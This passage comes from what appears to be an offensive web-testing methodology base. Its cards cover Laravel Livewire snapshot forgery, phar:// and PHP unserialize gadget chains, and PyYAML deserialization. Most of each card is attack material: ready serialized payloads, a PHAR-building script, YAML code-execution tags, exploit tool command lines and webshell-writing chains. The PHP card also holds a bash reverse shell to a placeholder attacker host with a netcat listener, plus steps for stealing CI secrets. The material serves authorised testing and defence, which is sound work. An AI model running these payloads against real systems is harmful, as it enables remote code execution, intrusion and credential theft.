- jwt_tool-style manual trust-boundary probing (duplicate names, malformed UTF-8, case variants, unknown members)


## Notes
- Risk is usually the COMPOSITION of parsers and trust decisions, not memory-unsafe parsing by itself
- Go 1.27 ships encoding/json/v2 + jsontext as standard: v2 rejects duplicate names and invalid UTF-8 by default, but existing encoding/json API stays v1-compatible — fingerprint the actual API/options per service
- Real cases: CouchDB CVE-2017-12635 duplicate-key admin bypass, Zoom XMPP/XML differential, GitLab 2025 SAML parser-confusion bypass
- Mitigations table: DisallowUnknownFields (note: does NOT reject duplicates), encoding/json/v2 defaults, xml.Decoder.Strict, yaml.KnownFields(true), SafeConstructor/SnakeYAML>=2.0, libyaml 0.2.6, latest RapidJSON


## Related
- mass-assignment-cwe-915.md
- parameter-pollution.md#json-injection (HTTP parameter pollution / JSON key-collision)
- xxe-xee-xml-external-entity.md

---

<!-- card:livewire-hydration-synthesizer-abuse.md -->
### ▸ Laravel Livewire Hydration & Synthesizer Abuse
*source: `methodology/cards/vuln/livewire-hydration-synthesizer-abuse.md`*

# Laravel Livewire Hydration & Synthesizer Abuse

`pentesting-web/deserialization/livewire-hydration-synthesizer-abuse.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/livewire-hydration-synthesizer-abuse.md)

> Livewire 3's snapshot hydration treats synthetic tuples as a generic object-instantiation engine, letting an attacker with APP_KEY (forged checksum) or via CVE-2025-54068 (no APP_KEY, unchecked updates) instantiate arbitrary classes and reach phpggc POP chains for RCE.

## Fire when you see (fingerprints)
- POST requests to /livewire/update
- Snapshot JSON containing data, memo and checksum fields
- Script tag <script src="/livewire/livewire.js?id=HASH"> or ?v=HASH
- Synthetic tuples in snapshot: [value, {"s":"<key>", ...}] e.g. {"s":"form"}, {"s":"clctn"}, {"s":"mdl"}, {"s":"arr"}
- Filament admin/login pages (hydrate a form tuple: {"s":"form","class":"App\\Livewire\\Forms\\LoginForm"})
- Livewire v3 versions 3.0.0-beta.1 through 3.6.3 (CVE-2025-54068); fixed >=3.6.4


## Detection
- Fingerprint Livewire version by hashing /livewire/livewire.js?id=HASH and mapping to vulnerable releases
- Capture a legit /livewire/update request, decode components[0].snapshot, look for object-typed/untyped public properties
- Non-destructive check: Livepyre -c / --check probe
- Identify a component with an untyped public property (public $count;) or a pre-existing form tuple (Filament)


## Exploitation
- Signed path (APP_KEY known): forge snapshot by injecting nested tuples pointing at gadget classes and recompute checksum = hash_hmac('sha256', json_encode(snapshot_without_checksum), APP_KEY); keep _token/memo, replay
- Instantiation primitives via synthesizers: CollectionSynth (clctn) does new $meta['class']($value); FormObjectSynth (form) does new $meta['class']($component,$path) then assigns public props from children; ModelSynth (mdl) does new $class when key absent (zero-arg instantiation of any class)
- Function-call primitive: FnStream with {"__toString":"phpinfo"} + Flysystem ShardedPrefixPublicUrlGenerator casts prefix to string -> invokes attacker __toString callable (any no-arg function)
- Full RCE: adapt phpggc Laravel/RCE4 -> Illuminate\Bus\Queueable public $chained -> unserialize(array_shift($chained)) in dispatchNextJobInChain(); BroadcastEvent wrapper; chain builds PendingBroadcast -> Validator -> SerializableClosure Signed::__invoke -> call_user_func_array -> system($cmd)
- CVE-2025-54068 (no APP_KEY): updates are merged AFTER checksum validation; (1) set untyped public prop to [] so next snapshot stores [[],{"s":"arr"}]; (2) send updates where that prop contains deeply nested arrays embedding tuples like [<payload>,{"s":"clctn","class":"GuzzleHttp\\Psr7\\FnStream"}]; recursion honours attacker synth keys/classes because getMetaForPath trusts stale meta and updates are not checksum-covered
- Filament pre-auth: form tuple already present, send updates.form with nested malicious tuples directly (skips the scalar->arr setup step)
- Stealth: pass second FnStream callable [new Laravel\Prompts\Terminal(),'exit'] to end request with exit() instead of noisy exception


## Escalation
- Arbitrary class instantiation -> no-arg function call -> full RCE (system) via Queueable/BroadcastEvent + phpggc chain
- Pre-auth RCE on Filament login forms (no credentials, no APP_KEY needed with CVE-2025-54068)


## Bypasses
- Checksum HMAC bypassed by knowing APP_KEY (offline forging) OR sidestepped entirely via CVE-2025-54068 because updates aren't covered by the snapshot checksum
- Weak typing lets scalar property be coerced to array -> tuple, enabling synth metadata injection
- Recursion lets each nested array be reinterpreted as a fresh tuple so arbitrary s/class reach hydration mid-flight (pre-patch)


## Payloads
```
"updates": {"count": []}  (step 1, coerce to arr tuple)
"count": [[], {"s": "arr"}]  (resulting snapshot tuple)
[ <payload>, {"s":"clctn","class":"GuzzleHttp\\Psr7\\FnStream"} ]
{"form":[{...},{"s":"form","class":"App\\Livewire\\Forms\\LoginForm"}]}  (Filament)
FnStream constructor data { "__toString": "phpinfo" }
```


## Tools
- synacktiv/laravel-crypto-killer (livewire mode: ./laravel_crypto_killer.py exploit -e livewire -k base64:APP_KEY -j request.json --function system -p "bash -c 'id'")
- synacktiv/Livepyre (python3 Livepyre.py -u <url> -f system -p id ; -a base64:APP_KEY for signed path; -c check, -F skip version gate, -H/-P headers/proxy)
- phpggc (Laravel/RCE4 / RCE4Adapted)


## Notes
- Patch (commit ef04be7) adds hydratePropertyUpdate() which revalidates nested update values against original raw snapshot path, blocking synth/class switching mid-recursion
- Rotate APP_KEY after any disclosure - it enables offline snapshot forging regardless of code patches
- Defensive: explicitly type public properties; register only needed synthesizers; reject property JSON-type changes


## Related
- php-deserialization-+-autoload-classes.md
- phpggc gadget chains

---

<!-- card:phar-deserialization.md -->
### ▸ phar:// Deserialization (PHP Object Injection)
*source: `methodology/cards/vuln/phar-deserialization.md`*

# phar:// Deserialization (PHP Object Injection)

`pentesting-web/deserialization/phar-deserialization.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/phar-deserialization.md)

> A phar:// path passed to a PHP filesystem function auto-deserializes attacker-crafted PHAR metadata into a live object, triggering a gadget's magic method (e.g. destructor system()) for RCE on PHP 7.x.

## Fire when you see (fingerprints)
- PHP application (PHP < 8.0 for automatic metadata deserialization)
- Attacker-controlled path reaches file_exists()/filesize()/file_get_contents()/fopen() etc.
- Ability to upload a file whose path can be referenced as phar://<uploaded>
- A usable gadget class with a dangerous magic method (__destruct/__wakeup) present in the app
- On PHP 8.x: explicit Phar::getMetadata() call on an untrusted archive


## Detection
- Find a filesystem sink taking an attacker-influenced path; test with phar:// wrapper on an uploaded archive
- Identify an autoloadable gadget class whose __destruct/__wakeup reaches a dangerous sink
- On PHP 8.x, grep for Phar::getMetadata() on untrusted input (metadata no longer auto-deserializes)


## Exploitation
- Build a PHAR whose metadata is a serialized gadget object (setMetadata($object)) and upload it
- Trigger a filesystem function on phar://uploaded.phar (e.g. filesize) → metadata object reconstructed → magic method runs
- Example gadget: AnyClass::__destruct { system($this->data) } with $data='whoami'


## Escalation
- Destructor/wakeup gadget chain → arbitrary command execution (RCE)
- Craft the PHAR stub to begin with JPEG signature bytes (\xff\xd8\xff) to slip past naive content-type/signature checks on upload


## Bypasses
- JPEG magic-byte stub prefix to evade simplistic image-signature validation (does NOT bypass robust validation / real image parsing)


## Payloads
```
$phar=new Phar('test.phar'); $phar->startBuffering(); $phar->addFromString('test.txt','text'); $phar->setStub("\xff\xd8\xff\n<?php __HALT_COMPILER(); ?>"); $phar->setMetadata(new AnyClass('whoami')); $phar->stopBuffering();
filesize("phar://test.phar");
php --define phar.readonly=0 create_phar.php
```


## Tools
- php CLI with phar.readonly=0


## Notes
- PHP < 8.0: opening phar:// via stream wrapper auto-deserializes metadata; PHP 8.0+ defers it to Phar::getMetadata()
- Requires a usable gadget class already present in the target application
- Classic PHP object-injection technique (RIPS Technologies 2018)


## Related
- pentesting-web/deserialization
- PHP object injection / gadget chains
- file upload bypass

---

<!-- card:php-deserialization---autoload-classes.md -->
### ▸ PHP Deserialization + Autoload Classes
*source: `methodology/cards/vuln/php-deserialization---autoload-classes.md`*

# PHP Deserialization + Autoload Classes

`pentesting-web/deserialization/php-deserialization-+-autoload-classes.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/php-deserialization-+-autoload-classes.md)

> Abuse PHP unserialize() combined with spl_autoload_register and/or POP gadget chains (including cross-app composer autoload, PHPT coverage files, and TCPDF destructors) to turn deserialization into LFI, arbitrary file write/delete and RCE.

## Fire when you see (fingerprints)
- App calls unserialize() on user-controlled data (cookie, POST field, ?p= param, .coverage file)
- spl_autoload_register present that maps class names to file paths, replacing underscores with slashes
- Class name in serialized object becomes a filesystem path (e.g. O:10:"tmp_passwd":0:{} -> /tmp/passwd.php)
- Multiple composer webapps co-located in same container (vendor/autoload.php reachable by path)
- TCPDF / spipu/html2pdf (<=5.3.0) in use; <cert src=> block validated with file_exists()
- phpunit < 8.5.52/9.6.34/10.5.63/11.5.50/12.5.8 reading PHPT .coverage files in CI (CVE-2026-24765)
- WordPress GiveWP donation plugin <=3.14.1 (give_title field, give_process_donation action) CVE-2024-5932
- php < 8.0 with file_exists()/filesystem call touching a phar:// URL


## Detection
- Identify unserialize() sinks reachable from user input; check if any phpggc gadget exists in loaded libraries
- Search for spl_autoload_register that transforms class name into a require path (underscore->slash)
- Check whether a file-upload lets you drop a .php file to load directly via the autoloader
- Probe GiveWP donation endpoint /donations/<slug>/ with offline gateway and serialized give_title
- In CI, check if untrusted contributors can push .coverage / PHPT files that phpunit consumes


## Exploitation
- spl_autoload_register LFI: supply class name like tmp_passwd -> loads /tmp/passwd.php (no '/' or '.' allowed in class name, underscores become slashes)
- Load another co-located webapp's composer loader via class name like www_frontend_vendor_autoload -> /www/frontend/vendor/autoload.php, exposing its vulnerable libraries' gadgets
- Send serialized ARRAY carrying both the autoload-loader object AND the phpggc gadget in one request so the loader is in place when the gadget fires
- phpggc gadget (e.g. Guzzle/FW1, GuzzleHttp\Cookie\FileCookieJar) writes a PHP webshell to a writable dir (/tmp/a.php), then reuse autoload-LFI to include /tmp/a.php and execute
- May need to call the deserialization TWICE (first creates file, second loads it)
- PHPUnit PHPT: drop crafted .coverage file with serialized gadget from test deps; CI run deserializes -> RCE in runner container (steals CI secrets)
- TCPDF __destruct POP: craft object with file_id=-1 and imagekeys pointing under K_PATH_CACHE -> unlink() arbitrary file on GC
- html2pdf phar:// trigger: store malicious TCPDF object in Phar metadata, reference via <cert src="phar://..."> so file_exists() unserializes metadata
- GiveWP CVE-2024-5932: unauth POST give_title with POP chain (Stripe\StripeObject + Give\Vendors\Faker\ValidGenerator, \0*\0validator set to shell_exec) -> blind RCE


## Escalation
- LFI/autoload -> load phpggc gadget from sibling app -> arbitrary file write -> drop webshell -> RCE
- TCPDF destructor -> arbitrary file deletion (point sink at unlink)
- CI .coverage deserialization -> RCE in pipeline -> exfiltrate mounted cloud creds/deploy keys
- GiveWP blind RCE -> reverse shell via bash -c "bash -i >& /dev/tcp/ATTACKER/PORT 0>&1"


## Bypasses
- Class names cannot contain '/' or '.' -> rely on underscore->slash replacement in autoloader
- phpggc gadget attributes arriving empty after deserialization: edit chain.php to make all class properties public instead of private
- Bearer %128s-style parsers not relevant here; for Phar, rename archive.phar to .png and fake image stub to pass magic-byte checks
- TCPDF 6.9.3+ only unlinks paths with __tcpdf_<file_id>_ prefix and blocks non-file:// schemes -> target older versions; html2pdf 5.3.1+ added Security::checkValidPath()


## Payloads
```
O:10:"tmp_passwd":0:{}
O:28:"www_frontend_vendor_autoload":0:{}
a:2:{s:5:"Extra";O:28:"www_frontend_vendor_autoload":0:{}s:6:"Extra2";O:31:"GuzzleHttp\Cookie\FileCookieJar":4:{...writes <?php system(...) ?> to /tmp/a.php...}}
a:3:{...loader...;...FileCookieJar->/tmp/a.php...;s:6:"Extra3";O:5:"tmp_a":0:{}}
a:1:{s:4:"html";O:5:"TCPDF":2:{s:7:"file_id";i:-1;s:9:"imagekeys";a:1:{i:0;s:39:"/tmp/../tmp/do_not_delete_this_file.txt";}}}
<cert src="phar:///tmp/user_files/user_1/archive.png" privkey="phar:///tmp/user_files/user_1/archive.png" />
POST give_title=O:31:"Stripe\StripeObject":1:{...} (GiveWP CVE-2024-5932)
```


## Tools
- phpggc (phpggc -l | grep -E "OpenCart|Drupal|Yoast")
- EQSTLab CVE-2024-5932 PoC (uv run CVE-2024-5932-rce.py -u <form_url> -c '<cmd>')
- nc -lnvp PORT (reverse shell listener)


## Notes
- No gadget in current app is not a dead end: a sibling composer app in the same container may carry vulnerable libraries reachable via its autoload.php
- Blind output is common; use callback/reverse-shell payloads
- phpggc master adds chains continuously (OpenCart/RCE2, Drupal/FD1/SQLI1/XXE1, WordPress/YoastSEO/FW1) - update clone before searching


## Related
- phar-deserialization.md
- pentesting-mysql.md (INTO OUTFILE -> python .pth RCE)

---

<!-- card:python-yaml-deserialization.md -->
### ▸ Python YAML Deserialization to RCE (PyYAML / ruamel.yaml)
*source: `methodology/cards/vuln/python-yaml-deserialization.md`*

# Python YAML Deserialization to RCE (PyYAML / ruamel.yaml)

`pentesting-web/deserialization/python-yaml-deserialization.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/python-yaml-deserialization.md)

> When a YAML loader resolves Python-specific tags, parsing attacker-controlled YAML is effectively pickle.load() and yields arbitrary code/command execution.

## Fire when you see (fingerprints)
- App ingests user-supplied YAML (config upload, import feature, API body)
- Code uses yaml.load() / yaml.unsafe_load() / Loader=yaml.Loader|UnsafeLoader|FullLoader
- PyYAML < 5.4 pinned in requirements/vendored/appliance/Docker image
- ruamel.yaml with YAML(typ='unsafe')
- Custom tags registered: yaml.add_constructor / add_multi_constructor / yaml.YAMLObject subclass / yaml_loader = yaml.SafeLoader with app tags like !ENV !include !func !cmd


## Detection
- Loader behaviour: safe_load/SafeLoader = std types only; full_load/FullLoader rejects python tags in modern PyYAML (bypassable <5.4); unsafe_load/Loader = RCE sink
- Blind confirm with a delay gadget: !!python/object/apply:time.sleep [2]
- OOB confirm swapping gadget for urllib.request.urlopen / subprocess / os.system
- Grep sinks: rg 'yaml\.(load|full_load|unsafe_load)|Loader=yaml\.(Loader|UnsafeLoader|FullLoader)|add_(multi_)?constructor|YAML\(typ=.unsafe.\)'


## Exploitation
- unsafe_load reconstructs arbitrary python tags: !!python/object/apply:subprocess.Popen / os.system -> command execution
- Craft via __reduce__ class dumped with yaml.dump (returns (subprocess.Popen,('ls',)))
- PyYAML 5.1-5.3.1 FullLoader bypass via !!python/object/new (apply was removed but new still executes)
- Custom-constructor sink: even safe_load reaches file reads/imports/callable resolution/OS exec if app registers !cmd etc. (os.popen in constructor)


## Escalation
- time.sleep -> swap to subprocess/os.system for full RCE
- Read arbitrary files via gadget chains (open('flag.txt').read())


## Bypasses
- FullLoader (PyYAML 5.1-5.3.1) bypass with !!python/object/new tuple/map/type gadgets
- safe_load bypass when application registers custom constructors/tags (application gadget, not a PyYAML bug)


## Payloads
```
!!python/object/apply:time.sleep [2]
!!python/object/apply:subprocess.Popen - ls
FullLoader bypass: !!python/object/new:tuple [!!python/object/new:map [!!python/name:eval, ["__import__('os').system('id')"]]]
!!python/object/new:str state: !!python/tuple ['print(exec(...))', !!python/object/new:Warning state: {update: !!python/name:exec}]
custom tag: result: !cmd "id"  (with SafeLoader add_constructor('!cmd',os.popen...))
```


## Tools
- peas.py (j0lt-github python-deserialization-attack-payload-generator) - Pickle/PyYAML/jsonpickle/ruamel.yaml payloads


## Notes
- PyYAML 5.4 moved arbitrary python tags to UnsafeLoader and modern yaml.load() requires explicit Loader
- ruamel.yaml YAML(typ='unsafe') == unsafe PyYAML loader; docs deprecate it for typ='full'
- Bug class persists wherever old PyYAML stays installed or FullLoader is used on untrusted YAML


## Related
- Python pickle deserialization
- JSON XML YAML hacking
- CVE-2020-14343

---

